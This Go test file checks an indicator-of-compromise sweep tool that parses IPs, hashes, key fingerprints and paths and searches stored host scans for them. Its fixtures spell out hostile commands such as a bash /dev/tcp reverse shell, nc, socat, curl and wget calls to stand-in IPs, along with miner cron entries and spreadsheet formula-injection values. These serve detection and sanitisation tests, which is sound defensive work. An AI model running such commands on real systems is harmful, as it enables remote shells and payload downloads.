package sweep

import (
	"context"
	"encoding/csv"
	"encoding/json"
	"fmt"
	"math/rand"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/baseline"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

const (
	hashA = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
	keyFP = "SHA256:47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWG3hSuFU0"
)

func TestParse(t *testing.T) {
	for _, c := range []struct{ in, typ, value string }{
		{"1.2.3.4", TypeIP, "1.2.3.4"},
		{"1.2.3[.]4", TypeIP, "1.2.3.4"},
		{"1(.)2(.)3(.)4.", TypeIP, "1.2.3.4"},
		{"1.2.3.4:8080", TypeIP, "1.2.3.4"},
		{"hxxp://1.2.3[.]4:81/a.sh", TypeIP, "1.2.3.4"},
		{"hXXps[://]1.2.3.4/x", TypeIP, "1.2.3.4"},
		{"1.2.3.4/a.sh", TypeIP, "1.2.3.4"},
		{"::ffff:1.2.3.4", TypeIP, "1.2.3.4"},
		{"2001[:]db8::1", TypeIP, "2001:db8::1"},
		{"[2001:DB8:0::1]:443", TypeIP, "2001:db8::1"},
		{"fe80::1%eth0", TypeIP, "fe80::1"},
		{"10.1.2.3/8", TypeCIDR, "10.0.0.0/8"},
		{"::ffff:10.0.0.0/104", TypeCIDR, "10.0.0.0/8"},
		{strings.ToUpper(hashA), TypeSHA256, hashA},
		{"sha256:" + hashA, TypeSHA256, hashA},
		{keyFP, TypeSSHKey, keyFP},
		{"/tmp/.x", TypePath, "/tmp/.x"},
		{"'/dev/shm/a[.]b'", TypePath, "/dev/shm/a[.]b"},
		{".x", TypeName, ".x"},
		{"xmrig", TypeName, "xmrig"},
		{"evil.service", TypeName, "evil.service"},
		{"user@1000.service", TypeName, "user@1000.service"},
		{"update.sh", TypeName, "update.sh"},
	} {
		in, err := Parse(c.in)
		if err != nil || len(in.Indicators) != 1 || in.Indicators[0].Type != c.typ || in.Indicators[0].Value != c.value {
			t.Errorf("Parse(%q) = %+v %v, want %s %s", c.in, in, err, c.typ, c.value)
		}
	}
	for in, why := range map[string]string{
		"evil.example.com":                         "domain",
		"evil[.]com":                               "domain",
		"hxxp://evil[.]com/a":                      "domain",
		"evil.com:443":                             "domain",
		"bob@evil.com":                             "email",
		"d41d8cd98f00b204e9800998ecf8427e":         "MD5",
		"da39a3ee5e6b4b0d3255bfef95601890afd80709": "SHA-1",
		"4444":         "number",
		"1.2.3":        "number",
		"tmp/x":        "full path",
		"SHA256:short": "not a complete",
		"a\x1b[31mb":   "control",
		"a\u202eb":     "control",
		"/":            "root",
		"x*y":          "not an address",
	} {
		got, err := Parse(in)
		if err != nil || len(got.Indicators) != 0 || len(got.Unusable) != 1 || !strings.Contains(got.Unusable[0].Reason, why) {
			t.Errorf("Parse(%q) = %+v %v, want unusable (%s)", in, got, err, why)
		}
	}
	got, err := Parse("- 1.2.3.4,\n1.2.3[.]4\t xmrig ,, evil.com evil.com")
	if err != nil || len(got.Indicators) != 2 || len(got.Unusable) != 1 {
		t.Errorf("list: %+v %v", got, err)
	}
	for _, bad := range []string{"", " , - ", strings.Repeat("a ", MaxInput)} {
		if _, err := Parse(bad); err == nil {
			t.Errorf("Parse of %d bytes: no error", len(bad))
		}
	}
	var many []string
	for i := range MaxIndicators + 1 {
		many = append(many, fmt.Sprintf("n%d", i))
	}
	if _, err := Parse(strings.Join(many, " ")); err == nil {
		t.Error("too many indicators accepted")
	}
	if _, err := Parse(strings.Join(many[:MaxIndicators], " ")); err != nil {
		t.Error(err)
	}
}

func TestWholeTokens(t *testing.T) {
	for _, c := range []struct {
		ind, text string
		want      bool
	}{
		{"1.2.3.4", "curl http://1.2.3.4/x", true},
		{"1.2.3.4", "nc 1.2.3.4 4444", true},
		{"1.2.3.4", "bash -i >& /dev/tcp/1.2.3.4/4444", true},
		{"1.2.3.4", "socat TCP:1.2.3.4:443 -", true},
		{"1.2.3.4", "--host=1.2.3.4:80", true},
		{"1.2.3.4", "from 1.2.3.4.", true},
		{"1.2.3.4", "::ffff:1.2.3.4", true},
		{"1.2.3.4", "[::ffff:102:304]:80", true},
		{"1.2.3.4", "11.2.3.45", false},
		{"1.2.3.4", "11.2.3.4", false},
		{"1.2.3.4", "1.2.3.40", false},
		{"1.2.3.4", "1.2.3.4.5", false},
		{"1.2.3.4", "v1.2.3.4", false},
		{"1.2.3.4", "1.2.3.4_old", false},
		{"2001:db8::1", "ssh root@[2001:0db8:0::1]", true},
		{"2001:db8::1", "2001:db8::12", false},
		{"10.0.0.0/8", "ping 10.9.9.9", true},
		{"10.0.0.0/8", "ping 110.9.9.9", false},
		{"xmrig", "* * * * * /opt/xmrig -o pool", true},
		{"xmrig", "nohup xmrig;", true},
		{"xmrig", "/opt/xmrig/run", false},
		{"xmrig", "xmrig.conf myxmrig xmrig-proxy XMRIG", false},
		{"/tmp/.x", "sh -c '/tmp/.x'", true},
		{"/tmp/.x", "LD_PRELOAD=/tmp/.x:/b", true},
		{"/tmp/.x", "/tmp/.xx /a/tmp/.x /tmp/.x/y /tmp/.x.bak", false},
		{"/tmp/a(1)", "run /tmp/a(1) now", true},
		{"/tmp/a(1)", "run /tmp/a(1)2", false},
		{hashA, "echo " + hashA + "  file", true},
		{hashA, "a" + hashA, false},
		{keyFP, "key " + keyFP + " added", true},
		{keyFP, keyFP + "x", false},
	} {
		in, err := Parse(c.ind)
		if err != nil || len(in.Indicators) != 1 {
			t.Fatalf("%q: %+v %v", c.ind, in, err)
		}
		got := false
		newMatcher(in.Indicators).text(c.text, func(int) { got = true })
		if got != c.want {
			t.Errorf("%q in %q = %v", c.ind, c.text, got)
		}
	}
}

func newStore(t testing.TB) *store.Store {
	t.Helper()
	st, err := store.Open(context.Background(), filepath.Join(t.TempDir(), "dk.db"), "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	return st
}

// save stores a scan with its baseline items, as a scan would.
func save(t testing.TB, st *store.Store, host string, at time.Time, f collect.Facts, errs ...string) int64 {
	t.Helper()
	raw, err := json.Marshal(f)
	if err != nil {
		t.Fatal(err)
	}
	saved, err := st.ApplyScan(context.Background(), store.ScanInput{Target: host, StartedAt: at, Facts: raw, Errors: errs},
		func(json.RawMessage, []store.Item) (store.Plan, error) {
			var ops []store.ItemOp
			for _, it := range baseline.Derive(f, nil) {
				d, _ := json.Marshal(it.Data)
				ops = append(ops, store.ItemOp{Op: store.OpInsert, Kind: it.Kind, Key: it.Key, Label: it.Label, Data: d})
			}
			return store.Plan{Mode: store.ModeNormal, Items: ops}, nil
		})
	if err != nil {
		t.Fatal(err)
	}
	return saved.ScanID
}

func run(t *testing.T, st *store.Store, text string) *Result {
	t.Helper()
	in, err := Parse(text)
	if err != nil {
		t.Fatal(err)
	}
	res, err := Run(context.Background(), st, in)
	if err != nil {
		t.Fatal(err)
	}
	return res
}

func bad() collect.Facts {
	return collect.Facts{
		Sockets: []collect.Socket{
			{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 4444, Procs: []collect.SocketProc{{Name: ".x", PID: 9}}},
			{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.5", LocalPort: 50000, PeerAddr: "::ffff:1.2.3.4", PeerPort: 443},
		},
		Processes: []collect.Process{{PID: 9, Comm: ".x", Exe: "/tmp/.x (deleted)", Cmdline: "/tmp/.x -c 5.6.7.8", User: "www-data"}},
		Users:     []collect.User{{Name: "backdoor", UID: 1001, Shell: "/bin/sh"}},
		Cron:      []collect.CronEntry{{Source: "/etc/cron.d/u", User: "root", Schedule: "@reboot", Command: "/opt/u.sh"}},
		Units:     []collect.Unit{{Name: "evil.service", Path: "/etc/systemd/system/evil.service", ExecStart: "/opt/evil"}},
		Keys:      []collect.AuthKey{{User: "root", File: "/root/.ssh/authorized_keys", Type: "ssh-ed25519", Fingerprint: keyFP, Options: []string{`from="9.9.9.9"`}}},
		Files:     []collect.WatchedFile{{Path: "/etc/profile.d/a.sh", SHA256: hashA, Lines: []string{"wget 6.6.6.6/p"}}},
		Modules:   []collect.Module{{Name: "rootkit", Taint: "OE"}},
		SUID:      []collect.SUIDFile{{Path: "/usr/bin/bd", Owner: "root", Mode: "4755"}},
		ProcMem:   []collect.ProcAnomaly{{PID: 9, Kind: "library", Flags: "temp", Value: "/dev/shm/h.so"}},
	}
}

func TestEverySource(t *testing.T) {
	st := newStore(t)
	save(t, st, "web-1", time.Now(), bad())
	res := run(t, st, "1.2.3.4 5.6.7.8 9.9.9.9 6.6.6.6 "+hashA+" "+keyFP+
		" /tmp/.x .x www-data backdoor /opt/u.sh evil rootkit /usr/bin/bd /dev/shm/h.so")
	want := map[string]string{
		"1.2.3.4": "connection", "5.6.7.8": "process", "9.9.9.9": "sshkey", "6.6.6.6": "file", hashA: "file",
		keyFP: "sshkey", "/tmp/.x": "listener process", ".x": "listener process", "www-data": "process",
		"backdoor": "user", "/opt/u.sh": "cron", "evil": "unit", "rootkit": "module", "/usr/bin/bd": "suid",
		"/dev/shm/h.so": "process_memory",
	}
	for _, m := range res.Indicators {
		var kinds []string
		for _, s := range m.Sightings {
			kinds = append(kinds, s.Kind)
			if !s.InLatest || s.BaselineOnly || s.Host != "web-1" || s.FirstSeen.IsZero() || s.LastSeen.IsZero() {
				t.Errorf("%s: %+v", m.Value, s)
			}
		}
		for _, k := range strings.Fields(want[m.Value]) {
			if !strings.Contains(" "+strings.Join(kinds, " ")+" ", " "+k+" ") {
				t.Errorf("%s: seen as %v, want %s: %+v", m.Value, kinds, k, m.Sightings)
			}
		}
		if m.Summary != "seen on 1 host" {
			t.Errorf("%s: %s", m.Value, m.Summary)
		}
	}
}

func TestHistoryAndCoverage(t *testing.T) {
	st := newStore(t)
	ctx := context.Background()
	t0 := time.Now().Add(-100 * 24 * time.Hour).Truncate(time.Millisecond).UTC()
	t1, t2 := t0.Add(24*time.Hour), t0.Add(99*24*time.Hour)
	save(t, st, "web-1", t0, bad())
	save(t, st, "web-1", t1, bad())
	save(t, st, "web-1", t2, collect.Facts{}, "suid: skipped by your settings")
	save(t, st, "web-2", t2, collect.Facts{})
	if _, err := st.RecordError(ctx, "down", t2, 1, "refused"); err != nil {
		t.Fatal(err)
	}

	res := run(t, st, "backdoor 8.8.8.8 evil.com")
	m := res.Indicators[0]
	if len(m.Sightings) != 1 || m.Sightings[0].InLatest || !m.Sightings[0].FirstSeen.Equal(t0) || !m.Sightings[0].LastSeen.Equal(t1) {
		t.Errorf("history: %+v", m.Sightings)
	}
	miss := res.Indicators[1]
	if miss.Summary != NotSeen || len(miss.Hosts) != 0 {
		t.Errorf("miss: %+v", miss)
	}
	if fmt.Sprint(res.Hosts, res.Partial, res.NoScan) != "[web-1 web-2] [web-1] [down]" || !res.OldestScan.Equal(t0) || res.Scans != 4 {
		t.Errorf("coverage: %+v", res)
	}
	all := strings.Join(res.Coverage(), "\n") + res.CSV()
	if strings.Contains(strings.ToLower(all), "clean") || !strings.Contains(all, NotSeen) || !strings.Contains(all, "partial") || !strings.Contains(all, "domain") {
		t.Errorf("report: %s", all)
	}

	// Retention removes the old details; the baseline still remembers.
	if _, err := st.PruneFacts(ctx, t2.Add(-time.Hour)); err != nil {
		t.Fatal(err)
	}
	res = run(t, st, "backdoor")
	m = res.Indicators[0]
	if len(m.Sightings) != 1 || !m.Sightings[0].BaselineOnly || m.Sightings[0].InLatest || !m.Sightings[0].FirstSeen.Equal(t0) || !m.Sightings[0].LastSeen.IsZero() {
		t.Errorf("pruned: %+v", m.Sightings)
	}
	if res.Pruned != 2 || !res.OldestScan.Equal(t2) {
		t.Errorf("pruned coverage: %+v", res)
	}
}

func TestCapsAndCancel(t *testing.T) {
	st := newStore(t)
	var f collect.Facts
	for i := range 100 {
		f.Cron = append(f.Cron, collect.CronEntry{Source: "/etc/crontab", User: "root", Schedule: "@daily", Command: fmt.Sprintf("xmrig %d", i)})
	}
	for i := range 25 {
		save(t, st, fmt.Sprintf("h%02d", i), time.Now(), f)
	}
	res := run(t, st, "xmrig")
	m := res.Indicators[0]
	perHost := map[string]int{}
	for _, s := range m.Sightings {
		perHost[s.Host]++
	}
	// 15 hosts fill the cap; the other 10 still show one place each.
	if !m.Capped || len(m.Hosts) != 25 || len(perHost) != 25 || perHost["h00"] != MaxPerHost || perHost["h24"] != 1 || len(m.Sightings) != MaxPerIndicator+10 {
		t.Errorf("caps: capped=%v hosts=%d sightings=%d %v", m.Capped, len(m.Hosts), len(m.Sightings), perHost)
	}
	if !strings.Contains(res.CSV(), "more places matched") {
		t.Error("the CSV does not say it was capped")
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	in, _ := Parse("xmrig")
	if _, err := Run(ctx, st, in); err == nil {
		t.Error("a canceled sweep returned a result")
	}
}

func TestHostileValuesAndCSV(t *testing.T) {
	st := newStore(t)
	save(t, st, "web-1", time.Now(), collect.Facts{
		Cron: []collect.CronEntry{
			{Source: "s", User: "u", Schedule: "=HYPERLINK(\"x\")", Command: "1.2.3.4"},
			{Source: "s", User: "u", Schedule: "a", Command: "1.2.3.4 \x1b]0;t\x07\u202e " + strings.Repeat("A", 100000)},
			{Source: "s", User: "u", Schedule: "b", Command: "1.2.3.4" + strings.Repeat(":", 100000) + strings.Repeat("1.", 100000)},
		},
		Modules: []collect.Module{{Name: "@SUM(1)"}},
	})
	res := run(t, st, "1.2.3.4 @SUM(1) +x -y =z")
	for _, s := range res.Indicators[0].Sightings {
		if len([]rune(s.Where)) > 203 || strings.ContainsAny(s.Where, "\x1b\x07\u202e") {
			t.Errorf("unclean: %q", s.Where)
		}
	}
	records, err := csv.NewReader(strings.NewReader(res.CSV())).ReadAll()
	if err != nil {
		t.Fatal(err)
	}
	quoted := 0
	for _, r := range records {
		for _, c := range r {
			if c != "" && strings.ContainsRune("=+-@\t\r\n", rune(c[0])) {
				t.Errorf("formula cell: %q", c)
			}
			if strings.HasPrefix(c, "'") {
				quoted++
			}
		}
	}
	if quoted < 3 {
		t.Errorf("only %d neutralized cells: %v", quoted, records)
	}
	for _, c := range []string{"=a", "+a", "-a", "@a", "\ta", "\ra"} {
		if safeCell(c) != "'"+c {
			t.Errorf("safeCell(%q)", c)
		}
	}

	// Stored facts that are not readable are reported, not skipped.
	if _, err := st.ApplyScan(context.Background(), store.ScanInput{Target: "odd", Facts: json.RawMessage(`{"users":`)},
		func(json.RawMessage, []store.Item) (store.Plan, error) {
			return store.Plan{Mode: store.ModeNormal}, nil
		}); err != nil {
		t.Fatal(err)
	}
	if res = run(t, st, "xmrig"); res.Unreadable != 1 || len(res.NoDetails) != 1 {
		t.Errorf("unreadable: %+v", res)
	}
}

// realistic is facts of about the size a small server gives.
func realistic(r *rand.Rand, host int) collect.Facts {
	f := collect.Facts{Host: collect.Host{Hostname: fmt.Sprintf("web-%d", host), Kernel: "6.8.0-generic"}}
	for i := range 160 {
		p := collect.Process{PID: 100 + i + r.Intn(3000), PPID: 1, User: "root", Comm: "worker", Cwd: "/", FD0: "/dev/null", FD1: "socket:[1234]", FD2: "socket:[1234]"}
		if i%2 == 0 {
			p.Exe = fmt.Sprintf("/usr/lib/systemd/systemd-%d", i)
			p.Cmdline = fmt.Sprintf("%s --config=/etc/app/%d.conf --listen 10.0.%d.%d:8080 --log-level info", p.Exe, i, host, i%250)
		}
		f.Processes = append(f.Processes, p)
	}
	for i := range 60 {
		f.Sockets = append(f.Sockets, collect.Socket{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.5", LocalPort: 40000 + i,
			PeerAddr: fmt.Sprintf("10.2.%d.%d", r.Intn(250), i), PeerPort: 443, Procs: []collect.SocketProc{{Name: "worker", PID: 101, FD: 4}}})
	}
	for i := range 40 {
		f.Users = append(f.Users, collect.User{Name: fmt.Sprintf("user%d", i), UID: 1000 + i, Home: fmt.Sprintf("/home/user%d", i), Shell: "/bin/bash"})
	}
	for i := range 25 {
		f.Cron = append(f.Cron, collect.CronEntry{Source: "/etc/crontab", User: "root", Schedule: "*/5 * * * *", Command: fmt.Sprintf("/usr/local/bin/job-%d --quiet >/dev/null 2>&1", i)})
	}
	for i := range 350 {
		f.Units = append(f.Units, collect.Unit{Name: fmt.Sprintf("app-%d.service", i), Path: fmt.Sprintf("/usr/lib/systemd/system/app-%d.service", i)})
	}
	for i := range 40 {
		w := collect.WatchedFile{Path: fmt.Sprintf("/etc/profile.d/%d.sh", i), SHA256: fmt.Sprintf("%064x", i), Size: 900, Owner: "root", Mode: "0644"}
		for j := range 25 {
			w.Lines = append(w.Lines, fmt.Sprintf("export PATH=$PATH:/opt/tool-%d/bin # set by setup", j))
		}
		f.Files = append(f.Files, w)
	}
	for i := range 100 {
		f.Modules = append(f.Modules, collect.Module{Name: fmt.Sprintf("mod_%d", i)})
	}
	for i := range 40 {
		f.SUID = append(f.SUID, collect.SUIDFile{Path: fmt.Sprintf("/usr/bin/suid%d", i), Owner: "root", Mode: "4755"})
	}
	return f
}

// BenchmarkSweep searches 25 hosts with 90 scans each.
func BenchmarkSweep(b *testing.B) {
	st := newStore(b)
	r := rand.New(rand.NewSource(1))
	size := 0
	for h := range 25 {
		for i := range 90 {
			f := realistic(r, h)
			if size == 0 {
				raw, _ := json.Marshal(f)
				size = len(raw)
			}
			save(b, st, fmt.Sprintf("web-%d", h), time.Now().Add(-time.Duration(i)*24*time.Hour), f)
		}
	}
	in, _ := Parse("203.0.113.7 198.51.100.0/24 " + hashA + " " + keyFP + " /tmp/.x xmrig")
	b.ResetTimer()
	for b.Loop() {
		res, err := Run(context.Background(), st, in)
		if err != nil || res.Scans != 25*90 {
			b.Fatal(err)
		}
	}
	b.ReportMetric(float64(size)/1024, "KB/scan")
}

// Every Exec line of a unit counts, not only ExecStart, and so do the signs
// of hidden processes.
func TestUnitCommandsAndHiddenProcesses(t *testing.T) {
	st := newStore(t)
	save(t, st, "web-1", time.Now(), collect.Facts{
		Units: []collect.Unit{{Name: "ssh.service", Path: "/etc/systemd/system/ssh.service.d/x.conf",
			Commands: []string{"ExecStartPre=/opt/pre.sh 7.7.7.7"}}},
		HiddenProcs: []collect.HiddenProc{
			{PID: 5, Kind: "unlisted", Name: "minerd"},
			{PID: 6, Kind: "mount", MountPoint: "/proc/6", Source: "/dev/vda1", Root: "/tmp/.empty"}},
	})
	res := run(t, st, "7.7.7.7 /opt/pre.sh minerd /tmp/.empty")
	for i, want := range []string{"unit", "unit", KindHidden, KindHidden} {
		m := res.Indicators[i]
		if len(m.Sightings) != 1 || m.Sightings[0].Kind != want {
			t.Errorf("%s: %+v, want one %s", m.Value, m.Sightings, want)
		}
	}
	if w := res.Indicators[0].Sightings; len(w) == 1 && !strings.Contains(w[0].Where, "/opt/pre.sh") {
		t.Errorf("the command is not shown: %q", w[0].Where)
	}
}

func TestParseReadsOwnTables(t *testing.T) {
	table := "indicator,type,result,host,where,first_seen,last_seen\n" +
		"/tmp/a b,path,seen in this case,web-1,\"Process, odd: 10.9.9.9\",2026-03-01T10:00:00Z,\n" +
		"'@reboot,name,seen in this case,web-1,x,,\n" +
		"/tmp/a b,path,seen in this case,web-2,x,,\n"
	in, err := Parse("\n" + table)
	if err != nil {
		t.Fatal(err)
	}
	if len(in.Indicators) != 2 || in.Indicators[0].Value != "/tmp/a b" || in.Indicators[1].Value != "@reboot" {
		t.Fatalf("%+v %+v", in.Indicators, in.Unusable)
	}
	// A table may be longer than a typed list, but is not unlimited.
	big := table + strings.Repeat("/x,path,seen in this case,h,w,,\n", MaxInput/20)
	if _, err := Parse(big); err != nil {
		t.Errorf("long table: %v", err)
	}
	for i := 0; i <= MaxTableIndicators; i++ {
		big += fmt.Sprintf("/n/%d,path,seen in this case,h,w,,\n", i)
	}
	if _, err := Parse(big); err == nil {
		t.Error("no limit on a table")
	}
}
